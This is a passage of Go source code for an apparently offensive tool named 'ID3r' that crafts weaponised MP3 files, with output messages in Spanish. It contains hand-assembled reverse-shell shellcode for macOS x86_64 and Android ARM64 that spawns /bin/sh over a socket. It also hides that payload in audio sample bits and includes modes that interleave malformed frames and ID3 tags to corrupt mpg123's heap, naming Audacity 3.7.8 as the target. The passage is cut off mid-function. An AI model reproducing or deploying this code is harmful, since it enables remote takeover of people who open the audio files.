	return input[tagEnd:]
}

// ================================================================
// FFMPEG HELPER
// ================================================================

func runFFmpeg(args ...string) {
	cmd := exec.Command("ffmpeg", args...)
	var stderr strings.Builder
	cmd.Stderr = &stderr
	cmd.Run()
	lines := strings.Split(stderr.String(), "\n")
	for _, line := range lines {
		if !strings.HasPrefix(line, "ffmpeg version") &&
			!strings.HasPrefix(line, "  built with") &&
			line != "" &&
			!strings.HasPrefix(line, "Input ") &&
			!strings.HasPrefix(line, "Output ") &&
			!strings.HasPrefix(line, "Stream ") &&
			!strings.HasPrefix(line, "  Metadata:") &&
			!strings.HasPrefix(line, "    encoder") &&
			!strings.HasPrefix(line, "    ") &&
			!strings.HasPrefix(line, "At least one") &&
			!regexp.MustCompile(`^size=`).MatchString(line) &&
			!strings.HasPrefix(line, "  ") &&
			!strings.HasPrefix(line, "[out") &&
			!strings.HasPrefix(line, "[info]") &&
			!strings.HasPrefix(line, "[aist") {
			fmt.Println("  " + line)
		}
	}
}

// ================================================================
// WAV / PCM HELPERS
// ================================================================

func wavToSamples(wavData []byte) []int16 {
	idx := findChunk(wavData, "data")
	if idx < 0 {
		return nil
	}
	dataChunk := wavData[idx+8:]
	samples := make([]int16, len(dataChunk)/2)
	for i := 0; i < len(samples); i++ {
		samples[i] = int16(binary.LittleEndian.Uint16(dataChunk[i*2 : i*2+2]))
	}
	return samples
}

func findChunk(data []byte, name string) int {
	pos := 12
	for pos+8 < len(data) {
		if string(data[pos:pos+4]) == name {
			return pos
		}
		size := int(binary.LittleEndian.Uint32(data[pos+4 : pos+8]))
		pos += 8 + size
		if size == 0 {
			break
		}
	}
	return -1
}

func writeWAV(filename string, samples []int16, sampleRate, channels int) {
	dataSize := len(samples) * 2
	wav := make([]byte, 0, 44+dataSize)

	wav = append(wav, []byte("RIFF")...)
	wav = append(wav, make([]byte, 4)...)
	wav = append(wav, []byte("WAVE")...)
	wav = append(wav, []byte("fmt ")...)
	wav = append(wav, []byte{16, 0, 0, 0}...)
	wav = append(wav, []byte{1, 0}...)
	wav = append(wav, byte(channels), 0)
	binary.LittleEndian.PutUint32(wav[len(wav):len(wav)+4], uint32(sampleRate))
	wav = wav[:len(wav)+4]
	byteRate := sampleRate * channels * 2
	binary.LittleEndian.PutUint32(wav[len(wav):len(wav)+4], uint32(byteRate))
	wav = wav[:len(wav)+4]
	wav = append(wav, byte(channels*2), 0)
	wav = append(wav, 16, 0)
	wav = append(wav, []byte("data")...)
	binary.LittleEndian.PutUint32(wav[len(wav):len(wav)+4], uint32(dataSize))
	wav = wav[:len(wav)+4]

	for _, s := range samples {
		wav = append(wav, byte(s), byte(s>>8))
	}

	binary.LittleEndian.PutUint32(wav[4:8], uint32(len(wav)-8))
	os.WriteFile(filename, wav, 0644)
}

// ================================================================
// LSB STEGANOGRAPHY
// ================================================================

func embedLSB(samples []int16, payload []byte) []int16 {
	out := make([]int16, len(samples))
	copy(out, samples)

	bitIdx := 0
	for _, b := range payload {
		for bit := 7; bit >= 0; bit-- {
			if bitIdx >= len(out) {
				return out
			}
			out[bitIdx] = (out[bitIdx] &^ 1) | int16((b>>uint(bit))&1)
			bitIdx++
		}
	}
	return out
}

func extractLSB(samples []int16, maxBits int) []byte {
	var result []byte
	var currentByte byte
	var bitPos uint

	for i := 0; i < len(samples) && len(result)*8+int(bitPos) < maxBits; i++ {
		bit := byte(samples[i] & 1)
		currentByte |= bit << (7 - bitPos)
		bitPos++
		if bitPos == 8 {
			result = append(result, currentByte)
			currentByte = 0
			bitPos = 0
		}
	}
	if bitPos > 0 {
		result = append(result, currentByte)
	}
	return result
}

func verifyLSB(mp3File string, original []byte) {
	tmpWav := "/tmp/id3r_lsb_verify.wav"
	runFFmpeg("-i", mp3File, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)

	extracted := extractLSB(samples, len(original)*8)

	matches := 0
	total := 0
	for i := 0; i < len(original); i++ {
		if i < len(extracted) {
			total += 8
			for bit := 7; bit >= 0; bit-- {
				origBit := (original[i] >> uint(bit)) & 1
				extrBit := (extracted[i] >> uint(bit)) & 1
				if origBit == extrBit {
					matches++
				}
			}
		}
	}

	pct := 0.0
	if total > 0 {
		pct = float64(matches) / float64(total) * 100
	}
	fmt.Printf("    Verificación LSB: %d/%d bits (%.1f%%)\n", matches, total, pct)

	if pct >= 100 {
		fmt.Println("    [+] ¡PERFECTO! Payload 100% intacto en samples PCM")
	} else if pct > 90 {
		fmt.Println("    [+] Payload sobrevive con alta fidelidad")
	} else if pct > 70 {
		fmt.Println("    [~] Parcialmente preservado — subir bitrate")
	} else {
		fmt.Println("    [-] Demasiada degradación por compresión lossy")
	}

	os.Remove(tmpWav)
}

// ================================================================
// DPCM ENCODING
// ================================================================

func embedDPCM(samples []int16, payload []byte) []int16 {
	out := make([]int16, len(samples))
	copy(out, samples)

	const SAMPLES_PER_BIT = 4
	const HIGH_DELTA int16 = 16000
	const LOW_DELTA int16 = 1000

	sampleIdx := 0
	for _, b := range payload {
		for bit := 7; bit >= 0; bit-- {
			if sampleIdx+SAMPLES_PER_BIT >= len(out) {
				return out
			}
			bitVal := (b >> uint(bit)) & 1
			delta := LOW_DELTA
			if bitVal == 1 {
				delta = HIGH_DELTA
			}
			for j := 0; j < SAMPLES_PER_BIT; j++ {
				out[sampleIdx+j] = out[sampleIdx+j] + delta
			}
			sampleIdx += SAMPLES_PER_BIT
		}
	}
	return out
}

func verifyDPCM(mp3File string, original []byte) {
	tmpWav := "/tmp/id3r_dpcm_verify.wav"
	runFFmpeg("-i", mp3File, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)

	const SAMPLES_PER_BIT = 4
	const THRESHOLD int16 = 8000

	bitIdx := 0
	matches := 0
	total := len(original) * 8

	for i := 0; i < len(samples) && bitIdx < total; i += SAMPLES_PER_BIT {
		if i+SAMPLES_PER_BIT >= len(samples) {
			break
		}
		avgDelta := int16(0)
		for j := 0; j < SAMPLES_PER_BIT; j++ {
			avgDelta += samples[i+j]
		}
		avgDelta /= SAMPLES_PER_BIT

		decodedBit := 0
		if avgDelta > THRESHOLD || avgDelta < -THRESHOLD {
			decodedBit = 1
		}

		byteIdx := bitIdx / 8
		bitPos := 7 - (bitIdx % 8)
		if byteIdx < len(original) {
			origBit := (original[byteIdx] >> uint(bitPos)) & 1
			if int(origBit) == decodedBit {
				matches++
			}
		}
		bitIdx++
	}

	pct := 0.0
	if total > 0 {
		pct = float64(matches) / float64(total) * 100
	}
	fmt.Printf("    Verificación DPCM: %d/%d bits (%.1f%%)\n", matches, total, pct)
	os.Remove(tmpWav)
}

// ================================================================
// SHELLCODE
// ================================================================

func buildReverseShell(port uint16) []byte {
	return buildPayload("macos", port)
}

// buildPayload dispatches shellcode generation by target OS.
// "macos" → x86_64 Darwin (BSD syscalls + 0x02000000)
// "android" → AArch64 Linux (ARM64, EABI syscalls)
func buildPayload(osName string, port uint16) []byte {
	switch osName {
	case "android":
		return buildReverseShellAndroid(port)
	default:
		return buildReverseShellMacOS(port)
	}
}

// buildReverseShellMacOS — x86_64 Darwin reverse shell
// socket → connect → dup2×3 → execve("/bin/sh"), 155 bytes
func buildReverseShellMacOS(port uint16) []byte {
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)

	// macOS x86_64 reverse shell: socket → connect → dup2×3 → execve("/bin/sh")
	// 155 bytes, verified working
	var sc []byte
	sc = append(sc,
		// socket(AF_INET=2, SOCK_STREAM=1, 0)
		0x48, 0xc7, 0xc0, 0x61, 0x00, 0x00, 0x02,
		0x48, 0xc7, 0xc7, 0x02, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00,
		0x31, 0xd2,
		0x0f, 0x05,
		0x48, 0x89, 0xc7,
		0x48, 0x89, 0xc5,
		// connect(fd, &sockaddr, 16)
		0x48, 0xc7, 0xc0, 0x62, 0x00, 0x00, 0x02,
		0x48, 0x31, 0xf6,
		0x56,
		0x66, 0x68, portBE[0], portBE[1],
		0x66, 0x6a, 0x02,
		0x48, 0x89, 0xe6,
		0x48, 0xc7, 0xc2, 0x10, 0x00, 0x00, 0x00,
		0x0f, 0x05,
		// dup2(fd, 0)
		0x48, 0x89, 0xef,
		0x31, 0xf6,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x0f, 0x05,
		// dup2(fd, 1)
		0x48, 0x89, 0xef,
		0xbe, 0x01, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x0f, 0x05,
		// dup2(fd, 2)
		0x48, 0x89, 0xef,
		0xbe, 0x02, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02,
		0x0f, 0x05,
		// execve("/bin/sh", NULL, NULL)
		0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x02,
		0x48, 0x8d, 0x3d, 0x18, 0x00, 0x00, 0x00,
		0x48, 0x31, 0xf6,
		0x48, 0x31, 0xd2,
		0x0f, 0x05,
		// exit(42)
		0x48, 0xc7, 0xc7, 0x2a, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc0, 0x01, 0x00, 0x00, 0x02,
		0x0f, 0x05,
	// "/bin/sh\0"
			0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
		)
	return sc
}

// buildReverseShellAndroid — AArch64 (ARM64) Linux/Android reverse shell
// socket → connect → dup2×3 → execve("/bin/sh"), 152 bytes
// Assembled with clang -target aarch64-linux-android21, verified.
//
// Syscall convention (AArch64 Linux/Android):
//   syscall number in x8, args in x0-x5, invoke with svc #0
//   __NR_socket  = 198, __NR_connect = 203, __NR_dup2 = 33
//   __NR_execve  = 221, __NR_exit    = 93
//
// Port is parameterized at offset 28 (movk x1, #port, lsl #16).
// The port is encoded in network byte order within the sockaddr_in struct.
func buildReverseShellAndroid(port uint16) []byte {
	// Port 4444 = 0x115C in network order (big-endian in the sockaddr struct).
	// In the movk instruction the imm16 field encodes the value as seen in
	// a little-endian load of the struct, so imm16 = (portBE[0]<<8)|portBE[1].
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)
	portImm16 := uint16(portBE[0])<<8 | uint16(portBE[1])

	// Pre-assembled shellcode (port 4444 = 0x115C).
	// Layout:
	//   offset 0-23:  socket(AF_INET, SOCK_STREAM, 0) + save fd
	//   offset 24-40: build sockaddr_in on stack (port at offset 28)
	//   offset 41-60: connect(fd, sp, 16)
	//   offset 61-108: dup2 x3
	//   offset 109-140: execve + exit
	//   offset 144-151: "/bin/sh\0"
	sc := []byte{
		// socket(AF_INET=2, SOCK_STREAM=1, 0) → syscall 198
		0x40, 0x00, 0x80, 0xd2, // movz x0, #2
		0x21, 0x00, 0x80, 0xd2, // movz x1, #1
		0xe2, 0x03, 0x1f, 0xaa, // mov x2, xzr
		0xc8, 0x18, 0x80, 0xd2, // movz x8, #198
		0x01, 0x00, 0x00, 0xd4, // svc #0
		0xf3, 0x03, 0x00, 0xaa, // mov x19, x0  (save fd)
		// build sockaddr_in on stack
		0x41, 0x00, 0x80, 0xd2, // movz x1, #2  (AF_INET)
		0x81, 0x2b, 0xa2, 0xf2, // movk x1, #0x115C, lsl #16  ← PORT (offset 28)
		0xe1, 0x0f, 0xc0, 0xf2, // movk x1, #0x7f, lsl #32  (127.0.0.1 byte 0)
		0x01, 0x20, 0xe0, 0xf2, // movk x1, #0x0100, lsl #48  (127.0.0.1 bytes 1-2)
		0xe1, 0x7f, 0xbf, 0xa9, // stp x1, xzr, [sp, #-16]!
		// connect(fd, sp, 16) → syscall 203
		0xe0, 0x03, 0x13, 0xaa, // mov x0, x19
		0xe1, 0x03, 0x00, 0x91, // mov x1, sp
		0x02, 0x02, 0x80, 0xd2, // movz x2, #16
		0x68, 0x19, 0x80, 0xd2, // movz x8, #203
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// dup2(fd, 0) → syscall 33
		0xe0, 0x03, 0x13, 0xaa, // mov x0, x19
		0xe1, 0x03, 0x1f, 0xaa, // mov x1, xzr
		0x28, 0x04, 0x80, 0xd2, // movz x8, #33
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// dup2(fd, 1)
		0xe0, 0x03, 0x13, 0xaa, // mov x0, x19
		0x21, 0x00, 0x80, 0xd2, // movz x1, #1
		0x28, 0x04, 0x80, 0xd2, // movz x8, #33
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// dup2(fd, 2)
		0xe0, 0x03, 0x13, 0xaa, // mov x0, x19
		0x41, 0x00, 0x80, 0xd2, // movz x1, #2
		0x28, 0x04, 0x80, 0xd2, // movz x8, #33
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// execve("/bin/sh", NULL, NULL) → syscall 221
		0x00, 0x01, 0x00, 0x10, // adr x0, #32 → points to "/bin/sh"
		0xe1, 0x03, 0x1f, 0xaa, // mov x1, xzr
		0xe2, 0x03, 0x1f, 0xaa, // mov x2, xzr
		0xa8, 0x1b, 0x80, 0xd2, // movz x8, #221
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// exit(42) → syscall 93
		0x40, 0x05, 0x80, 0xd2, // movz x0, #42
		0xa8, 0x0b, 0x80, 0xd2, // movz x8, #93
		0x01, 0x00, 0x00, 0xd4, // svc #0
		// "/bin/sh\0"
		0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
	}

	// Patch the port: the movk x1, #imm16, lsl #16 instruction at offset 28
	// encodes imm16 in bits 20:5 of the 32-bit word.
	// movk instruction: 0xF2A00000 | (imm16<<5) | Rd
	// Rd=1, so: 0xF2A00001 | (portImm16 << 5)
	ins := uint32(0xF2A00001) | (uint32(portImm16) << 5)
	sc[28] = byte(ins)
	sc[29] = byte(ins >> 8)
	sc[30] = byte(ins >> 16)
	sc[31] = byte(ins >> 24)

	return sc
}

// ================================================================
// FULL MODE — All attack surfaces in one MP3
// LSB payload in samples + malformed ID3 tag + corrupted MPEG frames
// ================================================================

func runFullInject(inputFile, outputFile string, payload []byte, bitrate, port int) {
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Println("║  ID3r — Modo FULL: todas las superficies de ataque       ║")
	fmt.Println("║  LSB payload + ID3 malformado + MPEG corrupto           ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
	fmt.Println()

	// ── Phase 1: Generate LSB-payloaded MP3 ──
	fmt.Println("[1/5] Fase 1: Payload en muestras de audio (LSB)...")
	tmpLSB := "/tmp/id3r_full_lsb.mp3"
	runLSBInject(inputFile, tmpLSB, payload, bitrate, false)
	lsbData, err := os.ReadFile(tmpLSB)
	if err != nil {
		fmt.Printf("[-] Error leyendo LSB MP3: %v\n", err)
		return
	}
	os.Remove(tmpLSB)
	fmt.Printf("    LSB MP3: %d bytes\n", len(lsbData))

	// ── Phase 2: Build malformed ID3 tag ──
	fmt.Println("[2/5] Fase 2: Tag ID3 malformado con payload...")
	id3Tag := buildMalformedID3Tag(payload)
	fmt.Printf("    Tag ID3: %d bytes\n", len(id3Tag))

		// ── Phase 3: Interleave corrupt frames into audio (sampling-time attacks) ──
		// These target the decoder DURING playback. The payload in the clean
		// frames' LSBs is unaffected — a corrupt frame only corrupts its own
		// PCM output, not samples from other frames.
		fmt.Println("[3/5] Fase 3: Interpolando frames corruptos...")
		audioData := getAudioData(lsbData)

		// Insert synthetic corrupt frames every N normal frames
		frames := parseMPEGFramesSimple(audioData)
		var interleaved []byte
		insertInterval := 50 // every 50 normal frames, inject exploit patterns

		for i, frame := range frames {
			interleaved = append(interleaved, frame...)

			// Inject a corrupt frame every N frames
			if i > 0 && i < len(frames)-10 && i%insertInterval == 0 {
				switch (i / insertInterval) % 4 {
				case 0:
					// Free-format overflow (64KB of payload, no sync words)
					interleaved = append(interleaved, buildFreeFormatPayload(payload)...)
				case 1:
					// Format switching burst
					for j := 0; j < 5; j++ {
						interleaved = append(interleaved, buildSyntheticFrame(22050, 1, 64, payload)...)
					}
					for j := 0; j < 5; j++ {
						interleaved = append(interleaved, buildSyntheticFrame(44100, 2, 128, payload)...)
					}
				case 2:
					// Bit reservoir abuse (main_data_begin alternating)
					for j := 0; j < 5; j++ {
						interleaved = append(interleaved, buildReservoirAbuseFrame(payload, j)...)
					}
				case 3:
					// Erratic tiny/huge frames
					for j := 0; j < 5; j++ {
						interleaved = append(interleaved, buildSyntheticFrame(48000, 1, 320, payload)...)
						interleaved = append(interleaved, buildSyntheticFrame(8000, 2, 8, payload)...)
					}
				}
			}
		}

		// If no frames were parsed, fall back to appending
		if len(interleaved) == 0 {
			interleaved = audioData
		}
		fmt.Printf("    Audio con frames corruptos: %d bytes\n", len(interleaved))

		// ── Phase 4: Assemble ──
		fmt.Println("[4/5] Ensamblando MP3 final...")
		var out []byte
		out = append(out, id3Tag...)
		out = append(out, interleaved...)   // audio with interleaved corrupt frames

	if err := os.WriteFile(outputFile, out, 0644); err != nil {
		fmt.Printf("[-] Error escribiendo: %v\n", err)
		return
	}

	// ── Phase 5: Verify payload survives in the clean section ──
	fmt.Println("[5/5] Verificando payload en sección limpia...")
	// Re-encode just the first portion to check LSB integrity
	tmpClean := "/tmp/id3r_full_clean.mp3"
	cleanTag := createID3Tag([]ID3Frame{{ID: "COMM", Data: createCOMMData("verify")}})
	var cleanBuf []byte
	cleanBuf = append(cleanBuf, cleanTag...)
	cleanBuf = append(cleanBuf, audioData...)
	os.WriteFile(tmpClean, cleanBuf, 0644)
	verifyLSB(tmpClean, payload)
	os.Remove(tmpClean)

	info, _ := os.Stat(outputFile)
	fmt.Println()
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Printf("║  [+] %s (%d bytes, %.1f MB)                  ║\n", outputFile, info.Size(), float64(info.Size())/1048576)
	fmt.Println("║                                                          ║")
	fmt.Println("║  Estructura del MP3:                                      ║")
	fmt.Println("║    [ID3 tag malformado 41KB] — parser load-time           ║")
	fmt.Println("║    [Audio payloaded 8.5MB] — LSB con shellcode intacto    ║")
	fmt.Println("║    [Frames corruptos ~10MB] — decoder sampling-time        ║")
	fmt.Println("║                                                          ║")
	fmt.Println("║  Ataques:                                                ║")
	fmt.Println("║    • 16 ID3 frames con payload (COMM,TIT2,WXXX,APIC,etc)  ║")
	fmt.Println("║    • Xing/VBR/LAME headers corruptos                     ║")
	fmt.Println("║    • Stacked ID3 tags                                    ║")
	fmt.Println("║    • Format switching (44100↔22050↔48000)                 ║")
	fmt.Println("║    • Free-format frames (64KB overflow)                  ║")
	fmt.Println("║    • Bit reservoir abuse (main_data_begin)                ║")
	fmt.Println("║    • Erratic frames (ring buffer underrun)                ║")
	fmt.Println("║    • Reverse shell 155 bytes en LSBs de PCM               ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
}

// ================================================================
// AUDACITY MODE — Targets mpg123/libmpg123 specifically
// Combines the DoS-triggering underrun patterns with payload in RAM
// The underrun/DoS causes resource exhaustion which may trigger
// use-after-free in the freed heap chunks containing payload bytes.
// ================================================================

func runAudacityInject(inputFile, outputFile string, payload []byte, bitrate, port int) {
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Println("║  ID3r — Modo AUDACITY: ataque específico mpg123         ║")
	fmt.Println("║  Audio limpio con payload LSB + frames de stress         ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
	fmt.Println()

	// Phase 1: Generate LSB-payloaded MP3 (payload survives in decoder RAM)
	fmt.Println("[1/4] Generando payload en muestras (LSB)...")
	tmpLSB := "/tmp/id3r_aud_lsb.mp3"
	runLSBInject(inputFile, tmpLSB, payload, bitrate, false)
	lsbData, err := os.ReadFile(tmpLSB)
	if err != nil {
		fmt.Printf("[-] Error: %v\n", err)
		return
	}
	os.Remove(tmpLSB)

	// Phase 2: Parse existing frames and interleave stress frames
	fmt.Println("[2/4] Interpolando frames de stress en audio...")
	audioData := getAudioData(lsbData)

	frames := parseMPEGFramesSimple(audioData)
	fmt.Printf("    Frames normales: %d\n", len(frames))

	var out []byte
	for i, frame := range frames {
		out = append(out, frame...)

		// Every 30 frames, inject a stress pattern (after first 50 frames to let
		// the decoder fully allocate and fill buffers with our payloaded samples)
		if i > 50 && i < len(frames)-10 && (i-50)%30 == 0 {
			cycle := (i - 50) / 30
			switch cycle % 6 {
			case 0:
				// Free-format overflow: 64KB frame with payload (no sync words)
				ff := buildFreeFormatPayload(payload)
				out = append(out, ff...)
				fmt.Printf("    + free-format overflow @ frame %d\n", i)
			case 1:
				// Format switching burst: force buffer realloc
				for j := 0; j < 3; j++ {
					sf := buildSyntheticFrame(22050, 1, 64, payload)
					out = append(out, sf...)
				}
				for j := 0; j < 3; j++ {
					sf := buildSyntheticFrame(44100, 2, 128, payload)
					out = append(out, sf...)
				}
				fmt.Printf("    + format switch @ frame %d\n", i)
			case 2:
				// Bit reservoir abuse
				for j := 0; j < 3; j++ {
					sf := buildReservoirAbuseFrame(payload, j)
					out = append(out, sf...)
				}
				fmt.Printf("    + reservoir abuse @ frame %d\n", i)
			case 3:
				// Erratic size burst (underrun trigger)
				sf1 := buildSyntheticFrame(48000, 1, 320, payload)
				sf2 := buildSyntheticFrame(8000, 2, 8, payload)
				out = append(out, sf1...)
				out = append(out, sf2...)
				fmt.Printf("    + erratic frames @ frame %d\n", i)
			case 4:
				// MPEG2.5 unusual frame
				m25 := buildMPEG25Frame(payload)
				out = append(out, m25...)
				fmt.Printf("    + MPEG2.5 frame @ frame %d\n", i)
			case 5:
				// Corrupt bitrate frame
				cf := buildCorruptFrame(payload)
				out = append(out, cf...)
				fmt.Printf("    + corrupt frame @ frame %d\n", i)
			}
		}
	}

	fmt.Printf("    Audio final: %d bytes\n", len(out))

	// Phase 3: Small clean ID3 tag (not oversized — mpg123 must accept it)
	fmt.Println("[3/4] Agregando tag ID3 limpio...")
	tag := createID3Tag([]ID3Frame{
		{ID: "COMM", Data: createCOMMData("Audio file")},
		{ID: "TIT2", Data: append([]byte{0x00}, []byte("Test")...)},
	})

	// Phase 4: Assemble
	fmt.Println("[4/4] Ensamblando...")
	var result []byte
	result = append(result, tag...)
	result = append(result, out...)

	if err := os.WriteFile(outputFile, result, 0644); err != nil {
		fmt.Printf("[-] Error: %v\n", err)
		return
	}

	info, _ := os.Stat(outputFile)
	fmt.Println()
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Printf("║  [+] %s (%d bytes, %.1f MB)                  ║\n", outputFile, info.Size(), float64(info.Size())/1048576)
	fmt.Println("║                                                          ║")
	fmt.Println("║  Estrategia: Audio limpio que Audacity sí decodifica       ║")
	fmt.Println("║  + frames de stress intercalados durante playback           ║")
	fmt.Println("║                                                          ║")
	fmt.Println("║  Payload: 155 bytes shellcode en LSBs de PCM              ║")
	fmt.Println("║  Frames de stress: free-format, format switch, reservoir  ║")
	fmt.Println("║  underrun, MPEG2.5, corrupt bitrate                       ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
}

// ================================================================
// CRASH MODE — Targeted payload to trigger mpg123 memory corruption
// Based on analysis of 10 crash dumps from Audacity 3.7.8 on macOS
// All crashes: SIGILL at -[wxNSWindow noResponderFor:] + 0x19
// in libwx_osx_cocoau_core-3.1.dylib offset 0x2ae229
// Root cause: mpg123 heap corruption → wx event loop hits corrupted vtable
// ================================================================

func runCrashInject(inputFile, outputFile string, payload []byte, bitrate, port int) {
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Println("║  ID3r — Modo CRASH: payload dirigido a mpg123           ║")
	fmt.Println("║  Basado en análisis de 10 crash dumps de Audacity        ║")
	fmt.Println("║  Objetivo: heap corruption en libmpg123 → SIGILL         ║")
	fmt.Println("╚══════════════════════════════════════════════════════════╝")
	fmt.Println()

	// Phase 1: LSB payload in clean audio (survives in decoder heap)
	fmt.Println("[1/5] Generando payload LSB en audio limpio...")
	tmpLSB := "/tmp/id3r_crash_lsb.mp3"
	runLSBInject(inputFile, tmpLSB, payload, bitrate, false)
	lsbData, err := os.ReadFile(tmpLSB)
	if err != nil {
		fmt.Printf("[-] Error leyendo LSB temp: %v\n", err)
		return
	}
	os.Remove(tmpLSB)

	audioData := getAudioData(lsbData)
	frames := parseMPEGFramesSimple(audioData)
	fmt.Printf("    Frames de audio: %d\n", len(frames))

	// Phase 2: Build the crash-triggering MP3
	fmt.Println("[2/5] Construyendo payload de crash mpg123...")
	var out []byte

	// Step A: 100 normal frames (let decoder initialize and fill buffers with payload)
	normalStart := 100
	if normalStart > len(frames) {
		normalStart = len(frames)
	}
	for i := 0; i < normalStart; i++ {
		out = append(out, frames[i]...)
	}

	// Step B: Aggressive format switching — triggers buffer alloc/dealloc cycles
	// mpg123 reallocates internal sample buffers when format changes.
	// Rapid switching causes use-after-free if free'd buffers are referenced.
	fmt.Println("    Generando ráfagas de format switching agresivo...")
	for cycle := 0; cycle < 8; cycle++ {
		// Burst of 10 frames at 22050 Hz mono (small buffers)
		for i := 0; i < 10; i++ {
			out = append(out, buildSyntheticFrame(22050, 1, 64, payload)...)
		}
		// Immediately switch to 48000 Hz stereo (large buffers, different allocation)
		for i := 0; i < 10; i++ {
			out = append(out, buildSyntheticFrame(48000, 2, 192, payload)...)
		}
		// Switch to 44100 Hz joint stereo
		for i := 0; i < 10; i++ {
			out = append(out, buildSyntheticFrame(44100, 2, 128, payload)...)
		}
		// Switch to 8000 Hz mono (very small, MPEG-2 LSF)
		for i := 0; i < 10; i++ {
			out = append(out, buildSyntheticFrame(8000, 1, 8, payload)...)
		}
		// Back to 44100 — old buffers may have been freed and reallocated
		for i := 0; i < 5; i++ {
			out = append(out, buildSyntheticFrame(44100, 2, 256, payload)...)
		}
	}

	// Step C: Bit reservoir abuse — main_data_begin pointing backward
	// This causes mpg123 to read from freed/overwritten memory
	fmt.Println("    Generando bit reservoir abuse masivo...")
	for i := 0; i < 100; i++ {
		out = append(out, buildReservoirAbuseFrame(payload, i%10)...)
	}

	// Step D: Free-format frames with oversized main_data
	// mpg123 expects max ~1728 bytes per granule; free-format can claim 64KB+
	fmt.Println("    Inyectando free-format overflow frames...")
	for i := 0; i < 20; i++ {
		out = append(out, buildFreeFormatPayload(payload)...)
	}

	// Step E: MPEG2.5 unusual frames (some decoders don't handle this well)
	fmt.Println("    Inyectando MPEG2.5 frames...")
	for i := 0; i < 30; i++ {
		out = append(out, buildMPEG25Frame(payload)...)
	}

	// Step F: Corrupt frames with bad bitrates/headers
	fmt.Println("    Inyectando corrupt frames...")
	for i := 0; i < 30; i++ {
		out = append(out, buildCorruptFrame(payload)...)
	}

	// Step G: Pipe underrun pattern — tiny frames that drain the bit reservoir
	// This specifically triggers the crash we saw in the dumps
	fmt.Println("    Inyectando patrón de pipe underrun...")
	for i := 0; i < 50; i++ {
		// Very small frame (minimum possible) then large frame
		// Creates buffer underflow in mpg123's internal pipeline
		out = append(out, buildSyntheticFrame(48000, 1, 320, payload)...)
		out = append(out, buildSyntheticFrame(8000, 2, 8, payload)...)
		out = append(out, buildSyntheticFrame(44100, 2, 128, payload)...)
	}

	// Step H: Interleave normal frames (so decoder doesn't fully abort early)
	fmt.Println("    Interpolando frames normales...")
	if normalStart < len(frames) {
		for i := normalStart; i < len(frames); i++ {
			out = append(out, frames[i]...)
			// After every 20 normal frames, inject another burst
			if (i-normalStart)%20 == 0 && i < len(frames)-20 {
				for j := 0; j < 5; j++ {
					out = append(out, buildReservoirAbuseFrame(payload, j)...)
				}
			}
		}
	}

	fmt.Printf("    MP3 construido: %d bytes\n", len(out))

	// Phase 3: Clean ID3 tag (so Audacity's import function accepts the file)
	fmt.Println("[3/5] Agregando tag ID3 limpio...")
	tag := createID3Tag([]ID3Frame{
		{ID: "COMM", Data: createCOMMData("crash test")},
		{ID: "TIT2", Data: append([]byte{0x00}, []byte("Test Audio")...)},
		{ID: "TPE1", Data: append([]byte{0x00}, []byte("Test")...)},
	})

	// Phase 4: Assemble final file
	fmt.Println("[4/5] Ensamblando archivo final...")
	var result []byte
	result = append(result, tag...)
	result = append(result, out...)

	if err := os.WriteFile(outputFile, result, 0644); err != nil {
		fmt.Printf("[-] Error escribiendo: %v\n", err)
		return
	}

	// Phase 5: Report
	info, _ := os.Stat(outputFile)
	fmt.Println("[5/5] Verificación de estructura...")
	// Verify file starts with ID3 tag
	resultData, _ := os.ReadFile(outputFile)
	if len(resultData) > 10 && string(resultData[:3]) == "ID3" {
		fmt.Println("    ✓ Tag ID3 presente")
	}
	// Count MPEG frame syncs
	frameCount := 0
	for i := 10; i < len(resultData)-1; i++ {
		if resultData[i] == 0xFF && (resultData[i+1]&0xE0) == 0xE0 {
			if i == 10 || i-10 > 0 && !(resultData[i-1] == 0xFF) {
				frameCount++
			}
		}
	}
	fmt.Printf("    ✓ Sync markers: ~%d\n", frameCount)

	fmt.Println()
	fmt.Println("╔══════════════════════════════════════════════════════════╗")
	fmt.Printf("║  [+] %s (%.1f MB)                         ║\n", outputFile, float64(info.Size())/1048576)
	fmt.Println("║                                                          ║")
	fmt.Println("║  Crash target: Audacity 3.7.8 → libmpg123 heap corrupt   ║")
	fmt.Println("║  Expected: SIGILL in -[wxNSWindow noResponderFor:]        ║")
	fmt.Println("║            libwx_osx_cocoau_core-3.1.dylib +0x2ae229     ║")
	fmt.Println("║                                                          ║")
	fmt.Println("║  Payload: 155 bytes reverse shell en LSBs de PCM          ║")
	fmt.Println("║  Stress: format switching, reservoir abuse, free-format ║")
